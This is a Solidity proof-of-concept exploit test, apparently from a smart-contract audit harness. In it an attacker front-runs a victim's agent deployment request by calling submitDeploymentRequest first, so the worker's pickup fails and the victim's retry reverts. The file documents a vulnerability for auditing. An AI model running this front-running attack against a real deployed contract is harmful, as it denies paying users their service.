// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_509_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xBAD);
    uint256 constant COST = 100e18;
    bytes32 constant P1 = keccak256("p1");
    bytes32 constant P2 = keccak256("p2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();
        bytes32 r1 = _createAgent(P1, "prop1", "url1");
        bytes32 r2 = _createAgent(P2, "prop2", "url2");

        _probeBefore(r1);
        _attack(r2);
        _probeAfter(r2);
        _assertRetryReverts();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(VICTIM, 3 * COST);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid, string memory prop, string memory url) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithToken(pid, prop, address(0), url, address(mockToken));
    }

    function _probeBefore(bytes32 r1) private {
        vm.prank(WORKER);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", P1, r1)
        );
        assertTrue(ok, "probe before failed");
    }

    function _attack(bytes32 r2) private {
        _attacker(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(P2, r2);
    }

    function _probeAfter(bytes32 r2) private {
        vm.prank(WORKER);
        bool ok = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", P2, r2)
        );
        assertFalse(ok, "DoS not demonstrated");
    }

    function _assertRetryReverts() private {
        vm.prank(VICTIM);
        vm.expectRevert();
        blueprint.createAgentWithToken(P2, "prop2", address(0), "url2", address(mockToken));
    }
}
